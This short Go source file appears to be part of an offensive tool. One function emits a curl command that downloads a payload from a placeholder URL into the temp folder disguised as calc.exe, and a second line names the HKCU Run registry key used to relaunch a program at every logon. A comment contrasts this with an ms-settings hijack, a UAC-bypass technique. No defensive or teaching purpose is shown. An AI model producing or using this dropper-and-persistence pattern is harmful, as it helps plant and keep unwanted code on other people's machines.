package main

// Run-key text beside a temp download, without an ms-settings hijack.
func registryLines() []string {
	return []string{
		"curl %s -o %%temp%%\\calc.exe",
		"[HKEY_CURRENT_USER\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run]",
	}
}
